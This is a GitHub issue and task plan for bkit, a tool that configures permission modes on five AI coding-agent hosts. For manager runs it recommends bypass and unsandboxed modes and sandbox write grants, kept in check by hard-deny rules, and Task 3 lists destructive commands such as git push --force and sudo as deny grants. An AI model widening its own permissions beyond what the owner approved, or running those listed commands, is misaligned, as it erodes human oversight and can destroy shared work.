## Session Prompt — this run's, newer than everything below

/bkit-build #1282 publish=false

## Issue description — oldest

**Second revision of 2026-12-29:** the December "Cursor CLI" test measured Grok Build. The separate Cursor CLI was tested on 29 December ([comment 8179546489](https://github.com/cbartens/bkit/issues/1282#issuecomment-8179546489)). The owner approved both changes that follow from it: Task 4 writes the tracker pre-approval for Cursor again, and the recommended start flags are `--force --approve-mcps`.

**Revision of 2026-12-29:** [#1358 — Record owner answers from the manager chat with no Allow prompt](https://github.com/cbartens/bkit/issues/1358) has landed, so nothing blocks this issue. Task 5 now carries the owner's two answers of 24 December 2026, Q103 A and Q134 A. References to code name symbols instead of line numbers.

**Revision of 2026-12-26 (owner decision):** #1358 removed the Allow prompt for owner answers on every host. This issue therefore lists no Antigravity `Ask` grants, ships no `ask` rows and no longer needs the Codex reviewer `user` for the manager chat. Where the revisions below disagree, this one wins.

**Revision of 2026-12-24 (owner decision):** what a manager may decide is the same on every host. The host settings here follow that rule, which changes the Codex reviewer guidance and narrows the Antigravity `Ask` grants. The owner approved the resulting sensitive items the same day, so none is pending.

**Revision of 2026-12-20, owner answers recorded:** this body folds in the finished field tests from [the field-test protocol](https://github.com/cbartens/bkit/issues/1282#issuecomment-7841703560). On 2026-12-20 the owner answered Q1 (drop; for Cursor replaced on 2026-12-29) and approved every sensitive item below; the build's plan acceptance remains.

### Narrative

The field tests ran every host and role (plain chat, subagent, manager, managed worker) against the protocol's winner rule: the run finishes unattended, guards and gates still work, nothing is loosened beyond that (the stricter setting wins a tie), and host features come first. They left four gaps between what bkit ships and what each host needs for a smooth `bkit-manage` run:

1. **Codex writes no `.codex/config.toml`** (`.bkit/core/engine/install/modules/codex.ts`; the comment above `CODEX_MANIFEST` in `.bkit/core/engine/install/manifest.ts` says so). Consumers hand-copy `[permissions.bkit]` ([#1257 — Feature: Unblock bkit worktrees in Codex CLI and Desktop](https://github.com/cbartens/bkit/issues/1257)) and `approval_policy = "on-request"`. Two more gaps showed up in the field: Codex's `:workspace` sandbox refuses writes to bkit's own runtime folders, so every build worker stalled on `bkit-machine-lock.sh` (lock files under `${XDG_CACHE_HOME:-$HOME/.cache}/bkit/`) and on `direnv allow` (allow hashes under `~/.local/share/direnv/allow/`); and the Codex Desktop picker item that loads the project profile is **`bkit`**, not **`Custom (config.toml)`**, which fell back to read-only.
2. **`bkit check` advisories disagree with the measured winners.**
   - Codex: the `approval-policy` advisory in `alignmentFindings` (`.bkit/core/engine/checks/after/host-permissions.ts`) recommends `"never"` or `"on-failure"`. `never` stops the manager's worker dispatches, and Codex CLI 0.179.0 rejects `on-failure`.
   - Claude: the `permission-mode` advisory in the same function flags `"default"` and `"plan"` but misses `"manual"`, which Claude Code 2.1.353 accepts and names as its prompting mode.
   - Antigravity: the `permission-preset` advisory in the same function matches `/ask|review|manual|strict|secure/i`, which misses `AGENT_PERMISSION_PRESET_DEFAULT`, the stored value of the **Request Review** preset that blocks `git worktree add`. Its action names Turbo only.
   - Antigravity: nothing reports missing native `Deny` grants. `/swarm` workers do not run the workspace plugin's hooks, so those grants are the only hard stop on a worker's `git push --force`.
3. **Codex tracker writes can stall.** With `approvals_reviewer = "auto_review"` and no project `[mcp_servers.<tracker>]` table with `default_tools_approval_mode = "approve"`, Codex used a host-bundled tracker connector and its automatic reviewer rejected a tracker comment as "publication". The `codex-mcp-approval` tip (`.bkit/core/engine/checks/tips/catalogue.ts`, `codexUnapprovedMcpServers` in `.bkit/core/engine/checks/tips/detect.ts`) only checks servers listed under `mcp-servers` whose table exists, so it misses a missing tracker table.
4. **`.bkit/core/.bkit/providers.md` § Smooth managed runs is wrong on four hosts**: it recommends `Custom (config.toml)` and `approval_policy = "never"` or `"on-failure"` for Codex, says Claude Desktop `Auto` refuses `set_remote_control` (not true on 19.39161.1), says to run OpenCode with `--auto` (which approves every `ask` row without asking; bkit ships none, so this concerns the consumer's own rows), and lacks the Cursor and Antigravity settings that worked.

The winning settings per host and role, which this change ships, checks or documents:

<!-- prettier-ignore -->
| Host | Plain chat and subagent | Manager and managed worker | Where it lives |
| --- | --- | --- | --- |
| Claude (CLI 2.1.353, Desktop 19.39161.1) | `acceptEdits` (shipped `defaultMode`) | **Bypass permissions** (`bypassPermissions`), after enabling **Allow bypass permissions mode** once in Settings > Code; workers inherit it; hooks, `deny` and `ask` stay enforced | App state; bkit ships `acceptEdits` already |
| Codex (CLI 0.179.0, Desktop 26.1215.40051) | `default_permissions = "bkit"`, `approval_policy = "on-request"`, reviewer `user` (strictest) or `auto_review`; Desktop picker item **`bkit`** | Same, plus the four `codex_app` per-tool approvals; picker item **`bkit`**. Reviewer `user` or `auto_review`, in the manager chat and in worker chats: an owner answer needs no prompt | Project `.codex/config.toml` (this change writes it); `approvals_reviewer` stays consumer-owned |
| Antigravity (App 2.41.3, CLI 1.6.1) | App preset **Auto** (`AGENT_PERMISSION_PRESET_AUTO`, strictest unattended) or **Turbo**; CLI `agy --mode auto` | **Turbo** (`AGENT_PERMISSION_PRESET_TURBO`) plus literal-prefix `Deny` grants | `~/.gemini/config/config.json`; bkit only reads it |
| Cursor (IDE 3.35.11, CLI 2026.12.23) | IDE Run Mode **Run Everything (Unsandboxed)** and the `github` MCP enabled in Customize → MCPs; CLI `--force --approve-mcps` | Same | IDE app state and a CLI flag; the CLI reads `.cursor/cli.json`, which carries the tracker pre-approval (this change writes it), and the IDE ignores that file |
| OpenCode (CLI and Desktop 2.6.5) | Shipped `.opencode/opencode.json` without `--auto`; Desktop **Auto-accept permissions** OFF | Same | Shipped project file |

### Success Criteria

- No setting, advisory or doc in this change says what a manager may decide. That lives only in `.bkit/workflows.md` § Managed-run ask-point authority and `Decision order` (`.agents/rules.md`), and it is the same on every host. The manager settles everything those rules allow. Anything else goes to the owner, who answers in the manager chat. No host's automatic reviewer or auto-approve setting answers for the owner: the agent records only what the owner said in a chat (`Owner's answers`, `.agents/rules.md` § Manager Rules).
- `bkit install --codex` and `bkit upgrade` write or non-destructively merge the project `.codex/config.toml`: root keys `default_permissions = "bkit"` and `approval_policy = "on-request"` above the first `[table]` header; `[permissions.bkit]` (`extends = ":workspace"`, `network.enabled = true`); `[permissions.bkit.filesystem.":workspace_roots"]` (`".git" = "write"`, `".git/hooks" = "read"`); `[permissions.bkit.filesystem]` (`"~/.cache/bkit" = "write"`, `"~/.local/share/direnv/allow" = "write"`), merged per key; and the four `codex_app` per-tool approvals. Consumer root keys, `approvals_reviewer`, `[mcp_servers.*]`, other `[plugins.*]` entries, consumer `[permissions.bkit.filesystem]` keys and stricter consumer values survive install, upgrade and `bkit uninstall --codex` verbatim. `bkit check` reports drift on a missing or changed managed entry, `approval_policy = "never"` included.
- `bkit check` advisories match the measured winners, and reads only:
  - Codex: a dangling home `default_permissions` selector is flagged, and no advisory recommends `"never"`, `"on-failure"` or home network and Git exceptions;
  - Claude: `"manual"` is flagged beside `"default"` and `"plan"`;
  - Antigravity: `AGENT_PERMISSION_PRESET_DEFAULT` is flagged with Auto / Turbo named, and missing literal-prefix `Deny` grants are flagged when the project installs Antigravity;
  - the `codex-mcp-approval` tip names the configured tracker when its `[mcp_servers.<tracker>]` table is missing or not approved.
- `bkit install`, `bkit upgrade`, `bkit check` and `bkit uninstall` leave every host's user-level config file byte-identical on all five hosts. A five-host parity test asserts the shipped hard-deny rules match and that no `ask` row ships.
- With Cursor installed and a tracker configured, `bkit install` and `bkit upgrade` write `Mcp(<tracker>:*)` into `permissions.allow` of `.cursor/cli.json`, beside the servers listed under `mcp-servers`, so a Cursor CLI started without `--force` runs tracker tools.
- `.bkit/core/.bkit/providers.md` documents the winners in the table above (Codex picker item `bkit`, `on-request`, the filesystem grants and tracker table guidance; Claude Bypass permissions; Antigravity preset names, grants and the `/swarm` hook limit; Cursor Run Everything (Unsandboxed) and the CLI flags `--force --approve-mcps`; OpenCode without `--auto`), and § Long-running shell commands records that an Antigravity background `run_command` wakes the agent.
- `pnpm build` updates `dist/`, `bkit upgrade` refreshes the mirrors, a fresh scratch consumer passes `install`, `check`, `upgrade` and `uninstall --codex`, and the real Codex binary confirms the shipped file in a Codex-trusted checkout.

### Edge Cases

<!-- prettier-ignore -->
| Scenario | Expected Behavior |
| --- | --- |
| Existing `.codex/config.toml` starts with `[mcp_servers.github]` (no root keys yet) | Merger inserts the two root keys above the first `[table]` header so Codex reads them at root scope, and adds the `[permissions.bkit*]` tables without disturbing `[mcp_servers.github]` |
| Consumer root key `model_auto_compact_token_limit = 300000` sits above `[mcp_servers.github]` | Stays above the first `[table]` header, untouched across install, upgrade and uninstall |
| Consumer `[permissions.bkit.filesystem]` already holds package-cache keys (for example `"~/.npm" = "write"`) | Merger adds only the two missing bkit keys and keeps every consumer key and value; uninstall removes only bkit's two keys, and the table only when it is then empty |
| Consumer sets one of bkit's filesystem keys to `"read"` | Stricter consumer value wins; no drift is reported for it |
| `XDG_CACHE_HOME` is set, so bkit's cache lives outside `~/.cache/bkit` | bkit writes only `~/.cache/bkit`; `providers.md` tells the consumer to add a key for their cache folder, which the merger then keeps |
| `bkit uninstall --codex` on a file holding only bkit entries vs one with consumer entries | Deletes `.codex/config.toml` when nothing else remains; otherwise keeps the consumer entries intact |
| Project config sets `approval_policy = "never"` | `bkit check` reports drift. Install and upgrade set `"on-request"` and keep the profile, consumer settings and MCP tables. A second run changes nothing |
| Consumer `[plugins."codex-app-tools@openai-bundled".mcp_servers.codex_app.tools]` already holds the four entries, a stricter value such as `"prompt"`, or other tools | Merger adds each missing entry of the four once, keeps stricter values and unrelated tools verbatim, treats the header as a table so no root key lands below it, and adds no `[mcp_servers.codex_app]`; uninstall removes only bkit-owned entries |
| Project `.codex/config.toml` sets `approvals_reviewer` | Merger keeps it through install, upgrade and uninstall |
| Home `~/.codex/config.toml` still sets legacy `sandbox_mode` | The `sandbox-mode` / `sandbox-override` advisory fires with the shorter action; bkit never edits the home file |
| Home `~/.codex/config.toml` writes a value as a single-quoted TOML literal string (`sandbox_mode = 'workspace-write'`, `default_permissions = 'bkit'`) | Read the same as the double-quoted form, so the same advisories fire (deferral `1257-feature-unblock-bkit-challenge-low-bkit-core-engine-checks-after-host-permissions-ts-240-d18dfde9`) |
| Home `default_permissions` names a profile the home file never defines, or `"bkit"` with no `[permissions]` table | Selector advisory names the home file and says to set `default_permissions = ":workspace"` there |
| No home selector, or the layered recovery (home `":workspace"` plus a home `[permissions.bkit]` at `extends = ":workspace"`) | No selector advisory |
| Home `approval_policy = "on-request"` | No advisory: the home `approval-policy` advisory is removed |
| Claude `permissions.defaultMode` is `"manual"`, `"default"` or `"plan"` | One `permission-mode` advisory: `acceptEdits` for chats, **Bypass permissions** for a manager chat |
| Claude `defaultMode` is `"acceptEdits"`, `"bypassPermissions"` or `"auto"` | No `permission-mode` advisory |
| Antigravity `userSettings.permissionPreset` is `AGENT_PERMISSION_PRESET_DEFAULT` | One `permission-preset` advisory naming **Request Review** and the fix (**Auto** for chats, **Turbo** for a manager) |
| Antigravity preset is `AGENT_PERMISSION_PRESET_AUTO` or `_TURBO` | No `permission-preset` advisory |
| Project installs Antigravity and `userSettings.globalPermissionGrants` lacks one or more of the listed `Deny` grants | One grants advisory listing only the missing grants |
| Project does not install Antigravity, or every listed grant is present | No grants advisory |
| The grants sit in the per-project file `~/.gemini/config/projects/<uuid>.json` instead of `config.json` | The grants advisory still fires, and its action says per-project grants count; bkit reads only `~/.gemini/config/config.json` |
| Configured tracker is `none` | The `codex-mcp-approval` tip ignores trackers |
| Cursor installed and the configured tracker is `none` | `.cursor/cli.json` gets no tracker entry; servers listed under `mcp-servers` still do |
| The configured tracker is also listed under `mcp-servers` | `.cursor/cli.json` holds its `Mcp(<tracker>:*)` entry once |
| Codex installed, tracker `github`, and `.codex/config.toml` has no `[mcp_servers.github]` table, or one without `default_tools_approval_mode = "approve"` | The `codex-mcp-approval` tip fires and names `github`; bkit writes no `[mcp_servers.*]` table |
| Codex binary absent, or no Codex-trusted checkout on the dogfood machine | The real Codex checks are recorded as not run with the reason (`1143-codex-live-check-untrusted-layer`); the test suite does not depend on the binary |

### Derived Test Matrix

<!-- prettier-ignore -->
| Test description | Type | Target file |
| --- | --- | --- |
| `mergeCodexConfigToml` and `stripCodexConfigToml` place root keys above the first `[table]`, keep consumer root keys and `[mcp_servers.*]` tables, are idempotent, and strip cleanly on uninstall | unit | `.bkit/core/engine/install/codex-config.test.ts` |
| The merger keeps `approvals_reviewer` and consumer `codex_app` plugin entries (fresh, existing, stricter) verbatim, adds no `[mcp_servers.codex_app]`, and writes no absolute path or `workspace_roots` grant | unit | `.bkit/core/engine/install/codex-config.test.ts` |
| The merger writes the four `codex_app` per-tool approvals once, keeps a stricter consumer value, writes no server-wide approval, and strip removes only bkit's entries | unit | `.bkit/core/engine/install/codex-config.test.ts` |
| The merger writes the `~/.cache/bkit` and `~/.local/share/direnv/allow` filesystem grants, keeps consumer `[permissions.bkit.filesystem]` keys and stricter values per key, and strip removes only bkit's two keys | unit | `.bkit/core/engine/install/codex-config.test.ts` |
| `install --codex`, `check`, and `uninstall --codex` create, drift-check, and strip `.codex/config.toml` while keeping consumer tables | integration | `.bkit/core/engine/install/modules/index.integration.test.ts` |
| `upgrade` adds `.codex/config.toml` to an existing Codex consumer without dropping `[mcp_servers.*]` | integration | `.bkit/core/engine/commands/install/upgrade.integration.test.ts` |
| `detectUserHostSettings` flags a dangling home `default_permissions` selector, never recommends `"never"`, `"on-failure"` or home network and Git exceptions, and emits no reviewer advisory | unit | `.bkit/core/engine/checks/after/host-permissions.test.ts` |
| Claude `"manual"` is flagged beside `"default"` and `"plan"`; Antigravity `AGENT_PERMISSION_PRESET_DEFAULT` is flagged and `_AUTO` / `_TURBO` are not | unit | `.bkit/core/engine/checks/after/host-permissions.test.ts` |
| The Antigravity grants advisory lists only missing literal-prefix `Deny` grants, and stays silent when all are present or the project does not install Antigravity | unit | `.bkit/core/engine/checks/after/host-permissions.test.ts` |
| `codexUnapprovedMcpServers` names the configured tracker when its table is missing or not approved, and ignores tracker `none` | unit | `.bkit/core/engine/checks/tips/detect.test.ts` |
| The `codex-mcp-approval` tip fires on a Codex install whose tracker table is missing and stays quiet once it is approved | unit | `.bkit/core/engine/checks/tips/catalogue.test.ts` |
| `.cursor/cli.json` pre-approves the configured tracker once, beside listed servers, and nothing for tracker `none` | unit | `.bkit/core/engine/install/cloud-env.test.ts` |
| A fresh `install --cursor --tracker=github` writes the tracker pre-approval on its first run | integration | `.bkit/core/engine/install/modules/index.integration.test.ts` |
| All five hosts ship matching hard-deny rules, the `.codex/config.toml` profile, and no `ask` row | integration | `.bkit/core/engine/install/modules/index.integration.test.ts` |
| Every host's user-level config fixture (`BKIT_CLAUDE_USER_CONFIG`, `BKIT_CODEX_USER_CONFIG`, `BKIT_OPENCODE_USER_CONFIG`, `BKIT_CURSOR_USER_CONFIG`, `BKIT_ANTIGRAVITY_USER_CONFIG`) stays byte-identical through `install`, `upgrade`, `check` and `uninstall` | integration | `.bkit/core/engine/install/modules/index.integration.test.ts` |

### Tasks

<!-- bkit:group 1 start -->
### TASK GROUP 1: Ship `.codex/config.toml` and align smooth-run settings and checks across all five hosts
<!-- bkit:task 1 start -->
- [ ] **TASK 1:** Build the non-destructive TOML helper for project `.codex/config.toml`
  - **CREATE:** `.bkit/core/engine/install/codex-config.ts`: pure `mergeCodexConfigToml(existing: string | null): string`, `stripCodexConfigToml(existing: string): string | null`, and `writeCodexConfigToml(cwd: string, dryRun: boolean): { path: string; wrote: boolean }` managing:
    - root keys `default_permissions = "bkit"` and `approval_policy = "on-request"`, always above the first `[table]` header;
    - `[permissions.bkit]` (`extends = ":workspace"`, `network.enabled = true`);
    - `[permissions.bkit.filesystem.":workspace_roots"]` (`".git" = "write"`, `".git/hooks" = "read"`);
    - `[permissions.bkit.filesystem]` (`"~/.cache/bkit" = "write"`, `"~/.local/share/direnv/allow" = "write"`), merged per key; a consumer key or a stricter consumer value wins;
    - the four `codex_app` per-tool approvals under `[plugins."codex-app-tools@openai-bundled".mcp_servers.codex_app.tools]` (`create_thread`, `send_message_to_thread`, `attach_worktree`, `set_thread_archived`, each `approval_mode = "approve"`), per tool and never server-wide; a stricter consumer value wins;
    - every consumer root key and `[table]` section kept verbatim
  - **CREATE:** `.bkit/core/engine/install/codex-config.test.ts`: unit tests for fresh create, merge with `[mcp_servers.*]` at line 1, consumer root keys (`model_auto_compact_token_limit`), idempotency, drift correction (`approval_policy = "never"` → `"on-request"`), strip returning `null` vs the consumer remainder, consumer `approvals_reviewer` and plugin tables, the quoted dotted plugin header counted as a table, the four `codex_app` entries, and the per-key filesystem merge
  - **DONE WHEN:** `codex-config.test.ts` passes and every root key stays above the first `[table]` header
  - **TEST FIRST:**
    - `.bkit/core/engine/install/codex-config.test.ts` `merges bkit root keys above existing tables and preserves consumer keys and mcp_servers` fails before `codex-config.ts` exists
    - `.bkit/core/engine/install/codex-config.test.ts` `strips only bkit keys and tables on uninstall and returns null when empty` fails before `stripCodexConfigToml` exists
    - `.bkit/core/engine/install/codex-config.test.ts` `keeps approvals_reviewer and codex_app plugin tool approvals verbatim and writes no absolute path` fails before `mergeCodexConfigToml` exists
    - `.bkit/core/engine/install/codex-config.test.ts` `writes the four codex_app tool approvals once, keeps a stricter consumer value, and strips only bkit entries` fails before `mergeCodexConfigToml` exists
    - `.bkit/core/engine/install/codex-config.test.ts` `writes the bkit cache and direnv filesystem grants and keeps consumer filesystem keys per key` fails before `mergeCodexConfigToml` exists
<!-- bkit:task 1 end -->
<!-- bkit:task 2 start -->
- [ ] **TASK 2:** Wire `.codex/config.toml` into install, upgrade, check and uninstall, and align the Codex home advisories with it
  - **READ:** `runCodexModule` (`.bkit/core/engine/install/modules/codex.ts`, which calls `writeCodexRulesArtifact`), `CODEX_MANIFEST` (`.bkit/core/engine/install/manifest.ts`), the `writeCodexRulesArtifact` call in `.bkit/core/engine/commands/install/upgrade.ts`, `.bkit/core/engine/commands/install/uninstall.ts`, and `alignmentFindings` / `detectUserHostSettings` in `.bkit/core/engine/checks/after/host-permissions.ts` (called from `.bkit/core/engine/checks/after/index.ts`)
  - **UPDATE:** `.bkit/core/engine/install/modules/codex.ts`: call `writeCodexConfigToml(process.cwd(), dryRun)` in `runCodexModule` and record `ws.writes`
  - **UPDATE:** `.bkit/core/engine/commands/install/upgrade.ts`: call `writeCodexConfigToml(cwd, upgradeFlags.dryRun)` beside `writeCodexRulesArtifact`, so `bkit upgrade` and `bkit check` reconverge the file
  - **UPDATE:** `.bkit/core/engine/install/manifest.ts` (`CODEX_MANIFEST` and the comment above it) and `.bkit/core/engine/commands/install/uninstall.ts`: register `.codex/config.toml` and strip only bkit entries through `stripCodexConfigToml` on `bkit uninstall --codex`, deleting the file only when empty
  - **UPDATE:** `.bkit/core/engine/checks/after/host-permissions.ts` (reads only, never writes a home file):
    - pass `cwd` to `detectUserHostSettings` (and from `.bkit/core/engine/checks/after/index.ts`);
    - add an advisory when the home `default_permissions` names a profile (not starting with `:`) with no `[permissions.<name>]` table in the same file; it names the file and says to set `default_permissions = ":workspace"` there;
    - shorten the `sandbox-mode` / `sandbox-override` actions to: remove legacy `sandbox_mode` and `[sandbox_workspace_write]` from the home file, let the project `.codex/config.toml` that bkit writes supply the `bkit` profile, and pick the **`bkit`** item in the Codex Desktop picker; drop the advice to put network and Git exceptions in the home file;
    - remove the home `approval-policy` advisory, which recommends `"never"` or `"on-failure"`;
    - remove the `approvals-reviewer` advisory: it steers people away from `user`, and the reviewer is the consumer's own choice;
    - make `codexValue` accept single-quoted TOML literal strings (`'...'`) as well as double-quoted ones, as `codexPromptCalls` in the same file already does, so `detectUserHostSettings` emits the `sandbox-mode` and `sandbox-override` advisories whatever the quote style (deferral `1257-feature-unblock-bkit-challenge-low-bkit-core-engine-checks-after-host-permissions-ts-240-d18dfde9`)
  - **UPDATE:** `.bkit/core/engine/checks/after/host-permissions.test.ts`: isolated home fixtures through `BKIT_CODEX_USER_CONFIG` for the legacy override, missing home table, undefined profile, project-only setup and layered recovery; replace the `approval_policy = "untrusted"` alignment case with one that expects no reviewer advisory
  - **DEPENDS ON:** 1
  - **DONE WHEN:** the install, upgrade, check and uninstall integration tests in `index.integration.test.ts` and `upgrade.integration.test.ts` pass, and `host-permissions.test.ts` passes
  - **TEST FIRST:**
    - `.bkit/core/engine/install/modules/index.integration.test.ts` `install --codex writes .codex/config.toml, check detects drift, and uninstall strips only bkit entries` fails because `.codex/config.toml` is not written
    - `.bkit/core/engine/commands/install/upgrade.integration.test.ts` `upgrade merges bkit keys into existing .codex/config.toml without dropping consumer mcp_servers` fails because upgrade does not touch `.codex/config.toml`
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `flags a home default_permissions profile the home file never defines and names the file` fails because no selector advisory exists
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `never recommends approval_policy never or on-failure or home network and Git exceptions` fails on the current `approval-policy` and `sandbox-mode` actions
<!-- bkit:task 2 end -->
<!-- bkit:task 3 start -->
- [ ] **TASK 3:** Align the Claude and Antigravity advisories with the measured winners, add the Antigravity grants advisory, and extend the Codex tracker tip
  - **READ:** the Claude and Antigravity branches of `alignmentFindings` (`.bkit/core/engine/checks/after/host-permissions.ts`); `detectInstalledHostModules` (`.bkit/core/engine/install/hosts.ts`); `codexUnapprovedMcpServers` (`.bkit/core/engine/checks/tips/detect.ts`); the `codex-mcp-approval` tip and `codexApprovalTipText` (`.bkit/core/engine/checks/tips/catalogue.ts`); `readBkitConfig(cwd).issueTracker` (`.bkit/core/engine/shared/settings.ts`)
  - **UPDATE:** `.bkit/core/engine/checks/after/host-permissions.ts` (reads only):
    - Claude branch: flag `"manual"` beside `"default"` and `"plan"`; the action says `"acceptEdits"` for chats and **Bypass permissions** (Settings > Code, then the chat's Permission mode) for a manager chat;
    - Antigravity preset branch: also match `AGENT_PERMISSION_PRESET_DEFAULT`; the detect text names the **Request Review** preset, and the action names **Auto** (`AGENT_PERMISSION_PRESET_AUTO`) for chats and **Turbo** (`AGENT_PERMISSION_PRESET_TURBO`) for a manager;
    - new Antigravity grants advisory, only when `detectInstalledHostModules(cwd)` has `antigravity`: read `userSettings.globalPermissionGrants.deny` from `~/.gemini/config/config.json` and list each missing grant. List no `Ask` grant. `Deny`: `command(git push --force)`, `command(git push -f)`, `command(git push origin main)`, `command(git stash drop)`, `command(git stash clear)`, `command(bkit manage end)`, `command(./node_modules/.bin/bkit manage end)`, `command(sudo)`. The action says to add them in **Tool Permissions → Terminal Commands**, that matching is by literal command prefix (no `*`), that per-project grants in `~/.gemini/config/projects/<uuid>.json` also count, and that bkit does not write the file
  - **UPDATE:** `codexUnapprovedMcpServers` in `.bkit/core/engine/checks/tips/detect.ts`: also return the configured tracker (`readBkitConfig(cwd).issueTracker`, unless `none`) when `.codex/config.toml` has no enabled `[mcp_servers.<tracker>]` table with `default_tools_approval_mode = "approve"`; and the `codex-mcp-approval` tip text in `.bkit/core/engine/checks/tips/catalogue.ts`: name the tracker table and say Codex otherwise falls back to a host-bundled connector whose writes its reviewer can reject. bkit still writes no `[mcp_servers.*]` table
  - **UPDATE:** `.bkit/core/engine/checks/after/host-permissions.test.ts`, `.bkit/core/engine/checks/tips/detect.test.ts`, `.bkit/core/engine/checks/tips/catalogue.test.ts`: the tests below, with home fixtures through `BKIT_CLAUDE_USER_CONFIG` and `BKIT_ANTIGRAVITY_USER_CONFIG`
  - **DEPENDS ON:** 2
  - **DONE WHEN:** the five tests below pass, every existing test in the three files still passes, and no test writes a home file
  - **TEST FIRST:**
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `flags Claude defaultMode manual beside default and plan` fails because `"manual"` yields no advisory
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `flags the Antigravity Request Review preset AGENT_PERMISSION_PRESET_DEFAULT and not Auto or Turbo` fails because `_DEFAULT` yields no advisory
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `lists missing Antigravity Deny grants only when the project installs Antigravity` fails because no grants advisory exists
    - `.bkit/core/engine/checks/tips/detect.test.ts` `names the configured tracker when its Codex mcp_servers table is missing or not approved` fails because only `mcp-servers`-listed tables are checked
    - `.bkit/core/engine/checks/tips/catalogue.test.ts` `codex-mcp-approval fires for a missing tracker table and stays quiet once it is approved` fails because the tip does not fire without an `mcp-servers` entry
<!-- bkit:task 3 end -->
<!-- bkit:task 4 start -->
- [ ] **TASK 4:** Pre-approve the configured tracker for the Cursor CLI, and add the five-host smooth-run parity test and the user-level byte-identical test
  - **READ:** `extractMcpServers` in `.bkit/core/engine/install/cloud-env.ts`: the servers a project lists under `mcp-servers`
  - **READ:** `readBkitConfig` in `.bkit/core/engine/shared/settings.ts`: its `issueTracker` names the configured tracker
  - **UPDATE:** `writeCursorCliPermissionsArtifact` in `.bkit/core/engine/install/cloud-env.ts`: `permissions.allow` also holds `Mcp(<tracker>:*)` for the configured tracker, unless it is `none`, with no duplicate of a listed server. The `deny` rows stay as they are. A fresh install must see the tracker chosen by `--tracker` on its first run
  - **UPDATE:** `.bkit/core/engine/install/cloud-env.test.ts`: the test below, and any existing case that expects an empty `allow` list while a tracker is configured
  - **READ:** the MCP parity and Claude tracker pre-approval tests in `.bkit/core/engine/install/modules/index.integration.test.ts`, and the two tests in `.bkit/core/engine/install/shell-permissions.test.ts` that already check that the shipped Claude and OpenCode files carry no `ask` row
  - **UPDATE:** `.bkit/core/engine/install/modules/index.integration.test.ts`: a five-host smooth-run test checking Claude, Codex (`.codex/config.toml` profile and filesystem grants, `bkit.rules`, `hooks.json`), OpenCode, Cursor and Antigravity for hard-deny parity, and for zero `ask` rows on Codex, Cursor and Antigravity
  - **UPDATE:** `.bkit/core/engine/install/modules/index.integration.test.ts`: in the same suite, seed a user-level config fixture for each host through its `BKIT_*_USER_CONFIG` variable and assert each stays byte-identical through `install`, `upgrade`, `check` and `uninstall`
  - **DEPENDS ON:** 3
  - **DONE WHEN:** `cloud-env.test.ts` passes, and `index.integration.test.ts` passes across all five hosts
  - **TEST FIRST:**
    - `.bkit/core/engine/install/cloud-env.test.ts` `cursor cli.json pre-approves the configured tracker once and skips tracker none` fails because only servers listed under `mcp-servers` are written
    - `.bkit/core/engine/install/modules/index.integration.test.ts` `fresh install --cursor --tracker=github writes the tracker pre-approval into .cursor/cli.json` fails because the `allow` list is empty
    - `.bkit/core/engine/install/modules/index.integration.test.ts` `all five hosts ship aligned smooth-run settings with matching hard denies and no stray ask rules` fails on the missing Codex config
    - `.bkit/core/engine/install/modules/index.integration.test.ts` `install, upgrade, check and uninstall leave every host's user-level config byte-identical` is a regression guard that already holds today, so show it can fail by touching one fixture inside the test once, see it red, then remove the touch
<!-- bkit:task 4 end -->
<!-- bkit:task 5 start -->
- [ ] **TASK 5:** Update docs and ledgers, build `dist/`, refresh mirrors, and verify by dogfood and real Codex
  - **READ:** `.bkit/authoring.md` § All Agent-Read Files and § Docs
  - **UPDATE:** `.bkit/core/.bkit/providers.md` (the host facts measured in the field tests are already on `dev` since 2026-12-20; this task adds only what becomes true once this issue's code ships):
    - § Codex sandbox profile for worktrees: bkit writes the profile into the project `.codex/config.toml`; add the `[permissions.bkit.filesystem]` grants (`~/.cache/bkit`, `~/.local/share/direnv/allow`, the pnpm store) and say a consumer adds package-cache or `XDG_CACHE_HOME` keys there, which bkit keeps; remove the `codex-cli 0.166.0` note on `default_permissions` loading;
    - § Permissions / auto-approve, Modes row: the Codex cell names the shipped project file and the **`bkit`** picker item; the OpenCode cell does not advise `opencode --auto` (the row already says it approves every `ask` row);
    - § Permissions / auto-approve, MCP line and § MCP servers, Codex row: bkit now writes `.codex/config.toml`, while `[mcp_servers.*]` stays consumer-owned; add the tracker table guidance (`default_tools_approval_mode = "approve"` on `[mcp_servers.<tracker>]`); drop the OpenCode `"<server>_*": "allow"` row, and say that the Cursor `Mcp(<server>:*)` row also covers the configured tracker (Q1);
    - § Smooth managed runs: add the per-host, per-role recommendations from the winners table in this body to the rows that already state the host facts. Claude: Bypass permissions for the manager, `acceptEdits` for chats. Codex: picker item **`bkit`**, `approval_policy = "on-request"`, reviewer `user` or `auto_review` for the manager chat and for workers, the four `codex_app` approvals, existing chats keep their old settings; replace the row's advice to keep `approvals_reviewer` off `"user"`, which contradicts this. Antigravity: Auto for chats, Turbo plus `Deny` grants for a manager. OpenCode: keep `--auto` and Desktop **Auto-accept permissions** off, and give the true reason: both silently approve every `ask` row. bkit ships none, so this protects the rows a consumer added (Q103 A). Cursor: **Run Everything (Unsandboxed)**, enable the tracker MCP in Customize → MCPs, CLI `--force --approve-mcps` (the Cursor CLI has no `--always-approve`; that flag belongs to Grok Build);
    - § Smooth managed runs, bullet **Matching manager and worker modes**: limit "must share the same permission class" to Claude Desktop's permission mode, where dropped messages were seen. Say that on Codex the profile and `approval_policy` must match, while `approvals_reviewer` may differ by chat (Q134 A);
    - § Guardrails live checks, user-file column: add the project `.codex/config.toml`;
    - § Permissions / auto-approve: name the Claude `manual`-mode advisory and the Antigravity `_DEFAULT` and grants advisory that Task 3 adds, with the fix each one states;
  - **UPDATE:** `docs/decisions.jsonl` via `bkit ledgers append`: one row superseding the "Codex writes no `.codex/config.toml`" clause of `modules-dispatch-render-and-reconcile-mechanics`, one row recording the per-host, per-role winners with the field-test comments as sources, and one update of `1280-managed-run-host-access-advice-kept`: the recommended Codex picker item becomes **`bkit`**, and the Full access and Antigravity access advice stays (Q103 A)
  - **UPDATE:** `docs/deferrals.jsonl` via `bkit ledgers append`: close `1143-claude-default-mode-manual-not-flagged`, which Task 3 fixes
  - **DEPENDS ON:** 4
